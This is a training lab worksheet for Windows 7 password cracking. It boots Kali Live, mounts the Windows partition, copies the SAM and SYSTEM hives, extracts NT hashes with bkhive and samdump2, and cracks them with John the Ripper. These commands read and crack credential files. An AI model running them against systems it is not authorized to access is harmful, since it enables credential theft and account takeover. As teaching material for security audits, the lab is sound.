# Week 3 – Day 5 (Friday): Windows 7 Password Cracking Lab

### Objective
Extract Windows 7 local account password hashes from the SAM file and audit them using John the Ripper.

### 1. Boot Kali Linux
1. Shut down Windows 7 VM.
2. Open **VM Settings → Add → CD/DVD Drive**.
3. Select `kali-linux-1.0.6-i386.iso`.
4. Enable **Connect at power on**.
5. Boot from the ISO and select Kali Live.

### 2. Mount Windows Partition

```bash
sudo -i
fdisk -l
ls /mnt
mount -o ro /dev/sda2 /mnt
ls /mnt/Windows/System32/config
```

### 3. Copy SAM and SYSTEM Files

```bash
mkdir -p /temp
cp /mnt/Windows/System32/config/SAM /temp/
cp /mnt/Windows/System32/config/SYSTEM /temp/
cd /temp
```

### 4. Extract Password Hashes

```bash
bkhive SYSTEM KEY
samdump2 SAM SYSTEM > PASSWORDS
```

### 5. Audit Hashes with John the Ripper

```bash
john --format=NT PASSWORDS
john --show --format=NT PASSWORDS
```

### 6. Clean Up

```bash
cd /
umount /mnt
rm -rf /temp
```

**Note:** Perform this lab only on your own or authorized Windows 7 VM. Never modify the original SAM or SYSTEM files.
